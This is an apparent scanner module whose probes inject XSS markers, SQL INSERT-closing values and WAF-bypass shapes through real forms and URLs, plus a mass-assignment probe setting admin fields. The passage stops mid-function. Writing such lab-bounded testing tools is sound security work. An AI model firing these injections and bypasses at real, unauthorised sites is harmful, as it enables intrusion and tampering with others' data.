"""Multi-step capability proof probes (capabilities round, 2026-12-07).

The single-request proof machinery (detection/signature.py + the
pipeline's re-verification gates) cannot see vulnerabilities whose
proof spans several requests or lives outside HTTP responses at all:
a stored payload that only harms on a LATER page, a DOM flow that only
exists in the page's own scripts, a privilege change that only shows
by comparing a protected page before and after an update, an object
identifier that one part of a site leaks and another part honours, a
record that only a ruder HTTP method discloses.

This module implements those flows as dedicated probes (tickets CT-2
through CT-8 from the accuracy round, guide section 7.6). Every probe
follows the project's proof doctrine, unchanged:

  * Confirmed requires the ticket's full demonstration, performed and
    recorded — never a weaker signal dressed up.
  * Anything less produces at most a Suspected lead whose proof text
    names the exact beat that failed, or no finding at all.
  * The decisive evidence is handed to the signature layer as marker
    telemetry (stored_xss_probe / dom_xss_probe / ... plus a verified
    flag); signature.py owns the grading, exactly like the canary
    probes (cross_identity_probe / mass_assignment_probe) before them.
  * Probes are bounded (per-ticket request budgets), skip setup/reset
    surfaces as targets, and clean up after themselves: when the
    target exposes a reset endpoint, the runner calls it once at the
    end so planted markers and mutated lab state do not persist.

State-changing probes never run in READ_ONLY_SAFE mode (the pipeline
does not invoke this module then).
"""

import base64
import json
import random
import re
import string
from typing import Any, Callable, Dict, List, Optional, Tuple
from urllib.parse import urljoin, urlparse

from bs4 import BeautifulSoup

import sys
import os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from config.logging_config import logger

# ---------------------------------------------------------------------------
# Shared helpers
# ---------------------------------------------------------------------------

_UUID_RE = re.compile(
    r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}")
_SENSITIVE_RECORD_RE = re.compile(
    r"(?i)(secret|master[_ ]?key|api[_ ]?key|access[_ ]?token|password|"
    r"private[_ ]?key|\"email\"|owner|tenant)")
_REFUSAL_TEXT_RE = re.compile(
    r"(?i)(403|forbidden|access denied|unauthorized|cross-tenant|not your|"
    r"permission denied)")
_SKIP_PATH_TOKENS = ("reset", "setup", "install", "logout", "delete")


def _token(n: int = 8) -> str:
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=n))


def _host(url: str) -> str:
    return urlparse(url).netloc


class FlowClient:
    """Cookie-aware wrapper over RequestEngine for multi-request flows.

    The engine builds a fresh HTTP client per request (no cookie jar),
    which breaks session-shaped flows (form token + session cookie).
    This wrapper carries cookies manually: it absorbs Set-Cookie
    headers and replays them on later requests of the same flow.
    """

    def __init__(self, request_engine):
        self.engine = request_engine
        self.cookies: Dict[str, str] = {}

    def send(self, method: str, url: str, **kwargs) -> Dict[str, Any]:
        headers = dict(kwargs.pop("custom_headers", None) or {})
        if self.cookies and not any(k.lower() == "cookie" for k in headers):
            headers["Cookie"] = "; ".join(
                f"{k}={v}" for k, v in self.cookies.items())
        resp = self.engine.send_request(
            method, url, custom_headers=headers or None, **kwargs)
        self._absorb(resp)
        return resp or {}

    def _absorb(self, resp: Dict[str, Any]) -> None:
        for key, value in ((resp or {}).get("response_headers") or {}).items():
            if str(key).lower() == "set-cookie" and value:
                pair = str(value).split(";", 1)[0]
                if "=" in pair:
                    name, val = pair.split("=", 1)
                    self.cookies[name.strip()] = val.strip()


def _parse_forms(page_url: str, body: str) -> List[Dict[str, Any]]:
    """Parse a page's forms into {action, method, fields{name:(type,value)}}."""
    forms = []
    try:
        soup = BeautifulSoup(body or "", "html.parser")
    except Exception:
        return forms
    for form in soup.find_all("form"):
        action = (form.get("action") or "").strip()
        action_url = urljoin(page_url, action) if action else page_url
        method = (form.get("method") or "GET").upper()
        fields: Dict[str, Tuple[str, str]] = {}
        for el in form.find_all(["input", "textarea", "select"]):
            name = (el.get("name") or "").strip()
            if not name:
                continue
            if el.name == "input":
                typ = (el.get("type") or "text").lower()
                if typ in ("submit", "button", "reset", "file", "image"):
                    continue
                value = el.get("value", "") or ""
            elif el.name == "textarea":
                typ = "textarea"
                value = el.text or ""
            else:
                typ = "select"
                value = el.get("value", "") or ""
            fields[name] = (typ, value)
        if fields:
            forms.append({"action": action_url, "method": method,
                          "fields": fields, "page": page_url})
    return forms


def _page_links(page_url: str, body: str) -> List[str]:
    links = []
    try:
        soup = BeautifulSoup(body or "", "html.parser")
    except Exception:
        return links
    for a in soup.find_all("a", href=True):
        href = (a["href"] or "").strip()
        if href and not href.startswith(("#", "javascript:", "mailto:", "tel:")):
            links.append(urljoin(page_url, href))
    return links


def _skippable(url: str) -> bool:
    path = urlparse(url).path.lower()
    return any(tok in path for tok in _SKIP_PATH_TOKENS)


class CapabilityContext:
    """Shared state for one scan's capability phase."""

    def __init__(self, target_url: str, request_engine, discovered_endpoints):
        self.target_url = target_url.rstrip("/")
        self.engine = request_engine
        self.discovered = discovered_endpoints or []
        self.pages: Dict[str, Dict[str, Any]] = {}   # url -> telemetry
        self.forms: List[Dict[str, Any]] = []
        self.links: List[str] = []
        self.reset_url: Optional[str] = None

    # -- fetching ------------------------------------------------------
    def fetch(self, url: str, client: Optional[FlowClient] = None) -> Dict[str, Any]:
        send = client.send if client is not None else self.engine.send_request
        try:
            return send("GET", url) or {}
        except Exception as exc:
            logger.warning("Capability fetch failed for %s: %s", url, exc)
            return {}

    def collect_pages(self, max_pages: int = 20) -> None:
        """Fetch the base page plus discovered GET pages (bounded).

        Records page telemetry, forms and links for every probe to
        share, so the phase's read traffic stays linear in site size.
        """
        candidates: List[str] = [self.target_url + "/"]
        for ep in self.discovered:
            url = ep.get("url") or ""
            if (ep.get("method") or "GET").upper() != "GET":
                continue
            if url and _host(url) == _host(self.target_url) and not _skippable(url):
                candidates.append(url)
        seen = set()
        for url in candidates:
            if len(self.pages) >= max_pages:
                break
            if url in seen:
                continue
            seen.add(url)
            resp = self.fetch(url)
            if resp.get("status_code") != 200:
                continue
            ctype = str((resp.get("response_headers") or {}).get(
                "content-type", "") or (resp.get("response_headers") or {}).get(
                "Content-Type", "")).lower()
            if "text/html" not in ctype:
                continue
            self.pages[url] = resp
            body = resp.get("response_body") or ""
            for form in _parse_forms(url, body):
                if not _skippable(form["action"]):
                    self.forms.append(form)
            for link in _page_links(url, body):
                if _host(link) == _host(self.target_url):
                    self.links.append(link)
                    if urlparse(link).path.rstrip("/").lower().endswith("/reset"):
                        self.reset_url = link
        # Dedup forms by (action, method, field names).
        uniq, keys = [], set()
        for form in self.forms:
            key = (form["action"], form["method"],
                   tuple(sorted(form["fields"].keys())))
            if key not in keys:
                keys.add(key)
                uniq.append(form)
        self.forms = uniq
        logger.info("Capability phase: %d pages, %d forms collected",
                    len(self.pages), len(self.forms))

    def cleanup(self) -> None:
        """Best-effort lab reset so planted markers/state do not persist."""
        if self.reset_url:
            try:
                self.engine.send_request("GET", self.reset_url)
                logger.info("Capability phase: lab reset called at %s",
                            self.reset_url)
            except Exception as exc:
                logger.warning("Capability cleanup reset failed: %s", exc)


def _result(attack_type: str, url: str, method: str, payload: str,
            parameter: str, telemetry: Dict[str, Any],
            baseline: Optional[Dict[str, Any]], proof_control: Dict[str, Any],
            proof_expected: str, proof_reason: str) -> Dict[str, Any]:
    return {
        "attack_type": attack_type, "url": url, "method": method,
        "payload": payload, "parameter": parameter, "telemetry": telemetry,
        "baseline_telemetry": baseline, "proof_control": proof_control,
        "proof_expected": proof_expected, "proof_reason": proof_reason,
    }


def _telemetry(resp: Dict[str, Any], url: str, method: str, payload: str,
               **markers) -> Dict[str, Any]:
    tele = {
        "url": (resp or {}).get("url") or url,
        "method": method,
        "payload": payload,
        "status_code": (resp or {}).get("status_code", 0),
        "response_size": (resp or {}).get("response_size", 0),
        "response_time": (resp or {}).get("response_time", 0.0),
        "response_body": (resp or {}).get("response_body", "") or "",
        "response_headers": (resp or {}).get("response_headers", {}) or {},
        "request_headers": (resp or {}).get("request_headers", {}) or {},
    }
    tele.update(markers)
    return tele


def _baseline_of(resp: Dict[str, Any]) -> Dict[str, Any]:
    return {
        "status_code": (resp or {}).get("status_code", 200),
        "response_size": (resp or {}).get("response_size", 0),
        "response_time": (resp or {}).get("response_time", 0.0),
        "response_body": (resp or {}).get("response_body", "") or "",
        "response_headers": (resp or {}).get("response_headers", {}) or {},
    }


_TEXT_FIELD_TYPES = {"text", "search", "email", "url", "tel", "textarea", ""}


def _text_fields(form: Dict[str, Any]) -> List[str]:
    return [name for name, (typ, _v) in form["fields"].items()
            if typ in _TEXT_FIELD_TYPES]


def _sibling_values(form: Dict[str, Any], overrides: Dict[str, str]) -> Dict[str, str]:
    """Form data with ordinary values everywhere except the overrides.

    Hidden fields keep the page's own values (CSRF tokens, ids);
    visible siblings get their page default or a plain word — never a
    blank that could manufacture an error of its own (accuracy rule 2).
    """
    data: Dict[str, str] = {}
    for name, (typ, value) in form["fields"].items():
        if name in overrides:
            data[name] = overrides[name]
        elif value:
            data[name] = value
        elif typ == "hidden":
            data[name] = value
        elif "mail" in name.lower():
            data[name] = "probe@example.com"
        else:
            data[name] = "test"
    return data


def _listing_candidates(ctx: CapabilityContext, form: Dict[str, Any]) -> List[str]:
    """Pages where a stored submission plausibly renders, bounded."""
    cands: List[str] = []
    def add(u):
        if u and u not in cands and _host(u) == _host(ctx.target_url):
            cands.append(u)
    add(form["page"])
    add(form["action"])
    add(ctx.target_url + "/")
    action_path = urlparse(form["action"]).path
    first_seg = "/" + action_path.strip("/").split("/")[0] if action_path.strip("/") else ""
    for link in ctx.links:
        p = urlparse(link).path
        if first_seg and (p == first_seg or p.startswith(first_seg + "/")):
            add(link)
        if any(tok in p.lower() for tok in
               ("admin", "list", "queue", "view", "feed", "comments", "posts")):
            add(link)
    for url in ctx.pages:
        add(url)
    return cands[:7]


def _marker_state(body: str, raw_shape: str, marker: str) -> str:
    """Classify how a marker appears in a body: 'raw', 'escaped', 'absent'."""
    if raw_shape and raw_shape in body:
        return "raw"
    if marker and marker in body:
        # The marker text survived but the attack shape did not: look
        # for the escaped form of the shape's signature characters.
        return "escaped"
    return "absent"


# ---------------------------------------------------------------------------
# CT-3 — DOM source->sink static trace
# ---------------------------------------------------------------------------

_DOM_SOURCES = [
    (r"location\.search", "location.search"),
    (r"location\.hash", "location.hash"),
    (r"location\.href", "location.href"),
    (r"document\.URL\b", "document.URL"),
    (r"document\.documentURI", "document.documentURI"),
    (r"document\.referrer", "document.referrer"),
    (r"window\.name\b", "window.name"),
    (r"document\.location", "document.location"),
]
_DOM_SINK_RES = [
    (re.compile(r"\.innerHTML\s*\+?=\s*([^;]+)"), "innerHTML"),
    (re.compile(r"\.outerHTML\s*\+?=\s*([^;]+)"), "outerHTML"),
    (re.compile(r"document\.write(?:ln)?\s*\(([^)]*)\)"), "document.write"),
    (re.compile(r"\.insertAdjacentHTML\s*\([^,]+,\s*([^)]*)\)"), "insertAdjacentHTML"),
    (re.compile(r"(?<![\w$.])eval\s*\(([^)]*)\)"), "eval"),
]
_DOM_SANITIZER_RE = re.compile(
    r"(DOMPurify\.sanitize|sanitizeHTML|escapeHtml|escapeHTML|encodeHTML|"
    r"\.textContent\s*=)")
_IDENT_RE = re.compile(r"[A-Za-z_$][\w$]*")


def _expr_tainted(expr: str, tainted: set, params_objects: set) -> Optional[str]:
    """Return the source label when `expr` carries user-controlled data."""
    for pattern, label in _DOM_SOURCES:
        if re.search(pattern, expr):
            return label
    for name in params_objects:
        if re.search(rf"\b{re.escape(name)}\s*\.\s*get\s*\(", expr):
            return "location.search (URLSearchParams)"
    for var in tainted:
        if re.search(rf"\b{re.escape(var)}\b", expr):
            return f"variable '{var}'"
    return None


def trace_dom_flow(script: str) -> Optional[Dict[str, str]]:
    """Trace a user-controlled source to an HTML sink in one script.

    Conservative taint: assignments propagate taint (including through
    ordinary method calls such as .replace(), which do not encode for
    HTML); an expression wrapped in a recognised sanitizer call is
    clean. Function parameters called with tainted arguments are
    tainted. Returns {source, sink, sink_expr} or None.
    """
    if not script:
        return None
    params_objects = set()
    for m in re.finditer(r"([A-Za-z_$][\w$]*)\s*=\s*new\s+URLSearchParams\s*\(([^)]*)\)", script):
        if any(re.search(p, m.group(2)) for p, _ in _DOM_SOURCES):
            params_objects.add(m.group(1))
    tainted: set = set()
    source_label: Dict[str, str] = {}
    assign_re = re.compile(r"(?:var\s+|let\s+|const\s+)?([A-Za-z_$][\w$]*)\s*=\s*([^;]+);")
    # Function parameters tainted by call sites with tainted arguments.
    func_params: Dict[str, List[str]] = {}
    for m in re.finditer(r"function\s+([A-Za-z_$][\w$]*)\s*\(([^)]*)\)", script):
        func_params[m.group(1)] = [p.strip() for p in m.group(2).split(",") if p.strip()]
    for _pass in range(4):
        changed = False
        for m in assign_re.finditer(script):
            var, expr = m.group(1), m.group(2)
            if var in tainted:
                continue
            if _DOM_SANITIZER_RE.search(expr) and "textContent" not in expr:
                # A sanitizer-wrapped value is clean only when the WHOLE
                # tainted input passes through it; a sanitizer call on an
                # unrelated sub-expression does not cleanse the rest.
                if re.search(r"(DOMPurify\.sanitize|sanitizeHTML|escapeHtml|escapeHTML|encodeHTML)\s*\([^)]*\)\s*$", expr.strip()):
                    continue
            label = _expr_tainted(expr, tainted, params_objects)
            if label:
                tainted.add(var)
                source_label[var] = label
                changed = True
        for fname, params in func_params.items():
            for call in re.finditer(rf"(?<![\w$.]){re.escape(fname)}\s*\(([^)]*)\)", script):
                args = call.group(1)
                if _expr_tainted(args, tainted, params_objects):
                    for p in params:
                        if p not in tainted:
                            tainted.add(p)
                            source_label[p] = f"argument of {fname}()"
                            changed = True
        if not changed:
            break
    for sink_re, sink_name in _DOM_SINK_RES:
        for m in sink_re.finditer(script):
            arg = m.group(1)
            if _DOM_SANITIZER_RE.search(arg) and "innerHTML" not in sink_name:
                continue
            label = _expr_tainted(arg, tainted, params_objects)
            if label:
                origin = label
                # Resolve variable chains back to the root source label.
                seen = set()
                while origin.startswith("variable '") and origin not in seen:
                    seen.add(origin)
                    var = origin.split("'")[1]
                    origin = source_label.get(var, origin)
                    if not origin.startswith("variable"):
                        break
                return {"source": origin, "sink": sink_name,
                        "sink_expr": (m.group(0) or "")[:160]}
    return None


# Static taint tracing is only sound on readable application
# scripts. Minified framework bundles (a React/Vue SPA ships one
# 500KB+ file containing every library's internals) are full of
# source-shaped and sink-shaped library code that is not the app's
# vulnerability — tracing them Confirmed a dozen bogus DOM-XSS
# findings on duck-store's bundle during the acceptance run. Scripts
# past this size are out of scope for the static tracer.
_DOM_SCRIPT_MAX_CHARS = 100_000


def probe_dom_xss(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-3: static source->sink trace over the pages' own scripts."""
    results = []
    seen_scripts = set()
    seen_traces = set()
    for page_url, resp in list(ctx.pages.items())[:12]:
        body = resp.get("response_body") or ""
        scripts: List[str] = []
        try:
            soup = BeautifulSoup(body, "html.parser")
        except Exception:
            continue
        for tag in soup.find_all("script"):
            if tag.get("src"):
                src = urljoin(page_url, tag.get("src"))
                if _host(src) == _host(ctx.target_url):
                    ext = ctx.fetch(src)
                    if ext.get("status_code") == 200:
                        scripts.append(ext.get("response_body") or "")
            elif tag.string and tag.string.strip():
                scripts.append(tag.string)
        flow = None
        for script in scripts:
            if len(script) > _DOM_SCRIPT_MAX_CHARS:
                continue  # framework bundle — see note above
            digest = hash(script)
            if digest in seen_scripts:
                continue
            seen_scripts.add(digest)
            flow = trace_dom_flow(script)
            if flow:
                break
        if not flow:
            continue
        trace_key = (flow["source"], flow["sink"], flow["sink_expr"])
        if trace_key in seen_traces:
            continue  # same script serving many routes = ONE finding
        seen_traces.add(trace_key)
        summary = (f"{flow['source']} reaches the {flow['sink']} sink "
                   f"unsanitized ({flow['sink_expr']})")
        tele = _telemetry(resp, page_url, "GET", "",
                          dom_xss_probe=True, dom_flow_verified=True,
                          dom_trace_summary=summary)
        results.append(_result(
            "XSS", page_url, "GET", "", "", tele, _baseline_of(resp),
            {"type": "static source-to-sink trace",
             "source": flow["source"], "sink": flow["sink"],
             "sink_expr": flow["sink_expr"]},
            "a user-controlled source (location.search / location.hash / "
            "document.URL / document.referrer / window.name) flows into an "
            "HTML sink (innerHTML-class) in the page's own scripts with no "
            "sanitizer in between, established by static trace",
            "core/capability_probes.py DOM tracer (CT-3) + signature.py "
            "XSS capability branch"))
        logger.info("CT-3 DOM flow verified on %s: %s", page_url, summary)
    return results


# ---------------------------------------------------------------------------
# CT-2 — Stored-XSS form flow
# ---------------------------------------------------------------------------

_STORED_SHAPES = [
    # (shape builder, kind) — marker embedded so the stored entry is
    # uniquely attributable to this probe.
    (lambda tok: f"<svg onload=alert(1)>{tok}", "element"),
    (lambda tok: f"{tok}\" onfocus=\"alert(1)\" autofocus=\"", "attribute"),
]


def _submit_form(ctx: CapabilityContext, client: FlowClient,
                 form: Dict[str, Any], overrides: Dict[str, str]) -> Dict[str, Any]:
    data = _sibling_values(form, overrides)
    if form["method"] == "GET":
        return client.send("GET", form["action"], query_params=data)
    return client.send("POST", form["action"], form_data=data)


def _find_on_pages(ctx: CapabilityContext, client: FlowClient,
                   candidates: List[str], raw_shape: str,
                   marker: str) -> Tuple[str, Optional[Dict[str, Any]], Optional[str]]:
    """Fetch listing candidates and classify the marker's rendering."""
    escaped_seen = None
    for url in candidates:
        resp = client.send("GET", url)
        if resp.get("status_code") != 200:
            continue
        body = resp.get("response_body") or ""
        state = _marker_state(body, raw_shape, marker)
        if state == "raw":
            return "raw", resp, url
        if state == "escaped" and escaped_seen is None:
            escaped_seen = (resp, url)
    if escaped_seen is not None:
        return "escaped", escaped_seen[0], escaped_seen[1]
    return "absent", None, None


def probe_stored_xss(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-2: submit unique markers through real form flows; verify on listing."""
    results = []
    post_forms = [f for f in ctx.forms if f["method"] == "POST"][:6]
    for form in post_forms:
        if not _text_fields(form):
            continue
        client = FlowClient(ctx.engine)
        # Fresh form page: session cookie + current hidden values (tokens).
        fresh = client.send("GET", form["page"])
        fresh_forms = _parse_forms(form["page"], fresh.get("response_body") or "")
        live_form = next((f for f in fresh_forms
                          if f["action"] == form["action"] and f["method"] == "POST"),
                         form)
        fields = _text_fields(live_form)[:3]
        if not fields:
            continue
        candidates = _listing_candidates(ctx, live_form)
        verified = None
        failure = None
        stored_any = False
        for field in fields:
            if verified:
                break
            # Benign control first: a plain unique marker must simply be
            # stored and shown as text — it proves the flow stores data.
            plain_tok = "ZZPLAIN" + _token()
            resp = _submit_form(ctx, client, live_form, {field: plain_tok})
            if resp.get("status_code") in (0, 405, 408):
                failure = "the form submission itself failed"
                continue
            state, _r, _u = _find_on_pages(ctx, client, candidates, "", plain_tok)
            if state in ("raw", "escaped"):
                stored_any = True
            for build, _kind in _STORED_SHAPES:
                tok = "ZZMK" + _token()
                shape = build(tok)
                resp = _submit_form(ctx, client, live_form, {field: shape})
                if resp.get("status_code") in (0, 405, 408):
                    continue
                state, listing_resp, listing_url = _find_on_pages(
                    ctx, client, candidates, shape, tok)
                if state == "raw":
                    verified = (field, shape, listing_resp, listing_url)
                    break
                if state == "escaped":
                    failure = ("the submitted marker was stored but rendered "
                               "ESCAPED on the listing page")
                elif failure is None:
                    failure = ("the submitted marker was not found on any "
                               "listing page after the form flow")
        if verified:
            field, shape, listing_resp, listing_url = verified
            tele = _telemetry(listing_resp, listing_url, "GET", shape,
                              stored_xss_probe=True, stored_marker_verified=True)
            results.append(_result(
                "XSS", form["action"], "POST", shape, field, tele,
                _baseline_of(fresh),
                {"type": "stored-flow controls",
                 "benign_marker": "plain unique marker stored and rendered as text",
                 "attack_marker": "unique marker payload rendered unescaped on the listing page",
                 "listing_url": listing_url},
                "a unique marker payload submitted through the real form "
                "flow is later rendered UNESCAPED on the listing page, "
                "while a benign marker control renders as plain text",
                "core/capability_probes.py stored-flow probe (CT-2) + "
                "signature.py XSS capability branch"))
            logger.info("CT-2 stored XSS verified: %s field=%s", form["action"], field)
        elif stored_any:
            # The flow demonstrably stores data, but the attack marker
            # did not come back unescaped: an honest Suspected lead.
            tele_resp = fresh
            tele = _telemetry(tele_resp, form["action"], "POST", "",
                              stored_xss_probe=True, stored_marker_verified=False,
                              capability_failure=failure or "marker not verified")
            results.append(_result(
                "XSS", form["action"], "POST", "", fields[0], tele,
                _baseline_of(fresh),
                {"type": "stored-flow controls",
                 "outcome": failure or "marker not verified"},
                "stored-flow demonstration (see CT-2 proof standard)",
                "core/capability_probes.py stored-flow probe (CT-2)"))
    return results


# ---------------------------------------------------------------------------
# CT-5 — Second-order chain: INSERT-shaped write, stored-script read
# ---------------------------------------------------------------------------

def _chain_shapes(size: int, marker: str) -> List[str]:
    """INSERT-tuple injection values for a tuple of `size` values
    counted from the injected field.

    The marker is placed at EVERY position in turn: which column the
    reading page renders is not knowable in advance (on s16 the public
    listing escapes the submitter column, while the description
    column renders raw — but only in the admin queue). Each position
    is tried with plain fillers and with privilege-shaped trailing
    fillers: the columns that gate the reading page usually follow
    the content column (a priority/status and a trusted/approved
    flag), so one variant fills the slots after the marker with
    'CRITICAL' / 1. Every value closes the current string literal,
    closes the tuple and comments out the remainder.
    """
    shapes = []

    def build(pos, priv):
        if pos == 0:
            lead, rest = marker, ["'x'"] * (size - 1)
        else:
            lead, rest = "x", ["'x'"] * (size - 1)
            rest[pos - 1] = f"'{marker}'"
        if priv:
            # Slots after the marker, in rest coordinates: for pos 0
            # the marker leads the tuple (all of rest follows it);
            # for pos >= 1 the marker sits at rest[pos - 1]. Edit
            # rest IN PLACE — a slice would silently drop the styling.
            after_idx = list(range(pos, len(rest)))
            if len(after_idx) >= 2:
                rest[after_idx[-2]] = "'CRITICAL'"
                rest[after_idx[-1]] = "1"
            elif len(after_idx) == 1:
                rest[after_idx[-1]] = "1"
        value = lead + "'"
        if rest:
            value += ", " + ", ".join(rest)
        return value + ") -- "

    for pos in range(size):
        for priv in (False, True):
            shape = build(pos, priv)
            if shape not in shapes:
                shapes.append(shape)
    return shapes[:24]


def probe_second_order(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-5: plant a marker via an INSERT-shaped write; verify at read stage."""
    results = []
    post_forms = [f for f in ctx.forms if f["method"] == "POST"][:4]
    for form in post_forms:
        client = FlowClient(ctx.engine)
        fresh = client.send("GET", form["page"])
        fresh_forms = _parse_forms(form["page"], fresh.get("response_body") or "")
        live_form = next((f for f in fresh_forms
                          if f["action"] == form["action"] and f["method"] == "POST"),
                         form)
        fields = _text_fields(live_form)[:2]
        if not fields:
            continue
        candidates = _listing_candidates(ctx, live_form)
        verified = None
        stage1_accepted = False
        failure = None
        for field in fields:
            if verified:
                break
            # Stage-1 control: a benign marker write must behave like an
            # ordinary submission (stored as data, never as markup).
            plain_tok = "ZZORD" + _token()
            _submit_form(ctx, client, live_form, {field: plain_tok})
            # Phase 1 — tuple sizing with token-only writes. The bare
            # token survives HTML escaping, so a listing hit at size L
            # proves a row with L values from this field actually
            # landed; no hit at any size means this field is not an
            # INSERT injection point the probe can use.
            size = None
            for L in range(1, 8):
                sz_tok = "ZZSZ" + _token()
                shape = sz_tok + "'" + (", 'x'" * (L - 1)) + ") -- "
                _submit_form(ctx, client, live_form, {field: shape})
                state, _r, _u = _find_on_pages(
                    ctx, client, candidates, sz_tok, sz_tok)
                if state != "absent":
                    size = L
                    break
            if size is None:
                continue
            stage1_accepted = True
            # Phase 2 — the real marker at every tuple position.
            tok = "ZZCH" + _token()
            marker = f"<svg onload=alert(1)>{tok}"
            for shape in _chain_shapes(size, marker):
                _submit_form(ctx, client, live_form, {field: shape})
                state, listing_resp, listing_url = _find_on_pages(
                    ctx, client, candidates, marker, tok)
                if state == "raw":
                    verified = (field, shape, listing_resp, listing_url)
                    break
                if state == "escaped" and failure is None:
                    failure = ("the planted marker reached the reading page "
                               "but rendered ESCAPED")
        if verified:
            field, shape, listing_resp, listing_url = verified
            tele = _telemetry(listing_resp, listing_url, "GET", shape,
                              second_order_probe=True, chain_verified=True)
            results.append(_result(
                "XSS", form["action"], "POST", shape, field, tele,
                _baseline_of(fresh),
                {"type": "two-stage chain controls",
                 "stage1": "INSERT-shaped write probe accepted; benign marker write behaved as ordinary data",
                 "stage2": "planted marker rendered ACTIVE and unescaped on the reading page",
                 "read_url": listing_url},
                "stage 1 plants a unique marker through an INSERT-shaped "
                "write probe; stage 2 finds the marker active and "
                "unescaped on the reading page; controls at both stages "
                "behave as ordinary data",
                "core/capability_probes.py second-order probe (CT-5) + "
                "signature.py XSS capability branch"))
            logger.info("CT-5 second-order chain verified: %s field=%s",
                        form["action"], field)
        elif stage1_accepted:
            tele = _telemetry(fresh, form["action"], "POST", "",
                              second_order_probe=True, chain_verified=False,
                              capability_failure=failure or
                              "the planted marker was not found active on any reading page")
            results.append(_result(
                "XSS", form["action"], "POST", "", fields[0], tele,
                _baseline_of(fresh),
                {"type": "two-stage chain controls",
                 "outcome": failure or "marker not active at read stage"},
                "two-stage chain demonstration (see CT-5 proof standard)",
                "core/capability_probes.py second-order probe (CT-5)"))
    return results


# ---------------------------------------------------------------------------
# CT-4 — WAF-bypass XSS shapes
# ---------------------------------------------------------------------------

_WAF_BYPASS_SHAPES = [
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<body onload=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<ScRiPt>alert(1)</ScRiPt>",
]
_WAF_BLOCK_TEXT_RE = re.compile(
    r"(?i)(blocked|firewall|\bwaf\b|request rejected|forbidden|"
    r"malicious|attack detected|security policy)")


def probe_waf_bypass(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-4: plain script blocked (control) + a bypass shape reflected."""
    results = []
    targets: List[Tuple[str, str, Dict[str, str]]] = []
    for ep in ctx.discovered:
        url = ep.get("url") or ""
        if (ep.get("method") or "GET").upper() != "GET" or not url:
            continue
        if _skippable(url) or _host(url) != _host(ctx.target_url):
            continue
        qfields = ep.get("query_fields") or []
        defaults = ep.get("query_defaults") or {}
        for field in qfields[:2]:
            targets.append((url, field, dict(defaults)))
    for form in [f for f in ctx.forms if f["method"] == "GET"][:4]:
        for field in _text_fields(form)[:2]:
            sib = {n: (v or "test") for n, (_t, v) in form["fields"].items()}
            targets.append((form["action"], field, sib))
    seen = set()
    for url, field, siblings in targets[:10]:
        key = (url, field)
        if key in seen:
            continue
        seen.add(key)
        ordinary = dict(siblings)
        ordinary[field] = "test"
        # Send via the engine with query_params so encoding is correct.
        try:
            baseline_resp = ctx.engine.send_request(
                "GET", url, query_params=ordinary) or {}
        except Exception:
            baseline_resp = {}
        control_payload = "<script>alert(1)</script>"
        try:
            control_params = dict(siblings)
            control_params[field] = control_payload
            control_resp = ctx.engine.send_request(
                "GET", url, query_params=control_params) or {}
        except Exception:
            continue
        control_body = control_resp.get("response_body") or ""
        if control_payload in control_body:
            continue  # plain reflection — the standard branch owns it
        blocked = (
            control_resp.get("status_code") in (403, 406, 501)
            or bool(_WAF_BLOCK_TEXT_RE.search(control_body))
            or control_payload.replace("<", "&lt;") in control_body
            or "<script" not in control_body.lower())
        verified = None
        for shape in _WAF_BYPASS_SHAPES:
            try:
                params = dict(siblings)
                params[field] = shape
                resp = ctx.engine.send_request(
                    "GET", url, query_params=params) or {}
            except Exception:
                continue
            body = resp.get("response_body") or ""
            ctype = str((resp.get("response_headers") or {}).get(
                "content-type", "") or "").lower()
            if shape in body and "text/html" in ctype:
                verified = (shape, resp)
                break
        if verified and blocked:
            shape, resp = verified
            tele = _telemetry(resp, url, "GET", shape,
                              waf_bypass_probe=True,
                              bypass_reflected_verified=True,
                              script_control_blocked=True)
            results.append(_result(
                "XSS", url, "GET", shape, field, tele,
                _baseline_of(baseline_resp),
                {"type": "waf-bypass controls",
                 "plain_script_control": "the plain <script> probe was blocked, stripped or rejected by the filter",
                 "bypass_shape": shape},
                "the plain <script> probe is blocked/stripped (recorded "
                "control) while a bypass shape is reflected verbatim and "
                "unescaped in the HTML response",
                "core/capability_probes.py WAF-bypass probe (CT-4) + "
                "signature.py XSS capability branch"))
            logger.info("CT-4 WAF bypass verified: %s field=%s shape=%s",
                        url, field, shape)
        elif blocked and not verified:
            tele = _telemetry(control_resp, url, "GET", control_payload,
                              waf_bypass_probe=True,
                              bypass_reflected_verified=False,
                              script_control_blocked=True,
                              capability_failure="every bypass shape was also blocked, stripped or encoded on this surface")
            # The control response may be a 403 (gate-blocked at the
            # signature layer); only record when it grades as a lead.
            if control_resp.get("status_code") not in (403, 404, 405, 429, 502, 503, 504):
                results.append(_result(
                    "XSS", url, "GET", control_payload, field, tele,
                    _baseline_of(baseline_resp),
                    {"type": "waf-bypass controls",
                     "outcome": "plain script blocked; no bypass shape reflected"},
                    "filter-bypass demonstration (see CT-4 proof standard)",
                    "core/capability_probes.py WAF-bypass probe (CT-4)"))
    return results


# ---------------------------------------------------------------------------
# CT-6 — Mass-assignment before/after flow (+ CT-7's update-id variant data)
# ---------------------------------------------------------------------------

_PRIVILEGED_FIELDS = {
    "role": "admin", "is_admin": True, "admin": True,
    "isAdmin": True, "user_role": "admin",
}


def _discover_update_flows(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """Find profile/settings update flows: JSON fetch calls in page
    scripts and POST forms with update-shaped actions."""
    flows: List[Dict[str, Any]] = []
    form_by_page: Dict[str, List[Dict[str, Any]]] = {}
    for form in ctx.forms:
        form_by_page.setdefault(form["page"], []).append(form)
    for page_url, resp in ctx.pages.items():
        body = resp.get("response_body") or ""
        page_forms = form_by_page.get(page_url, [])
        values: Dict[str, Any] = {}
        for form in page_forms:
            for name, (_t, v) in form["fields"].items():
                if v:
                    values[name] = v
        for m in re.finditer(
                r"fetch\s*\(\s*[\"'`]([^\"'`]+)[\"'`]\s*,\s*\{([^}]*)\}", body):
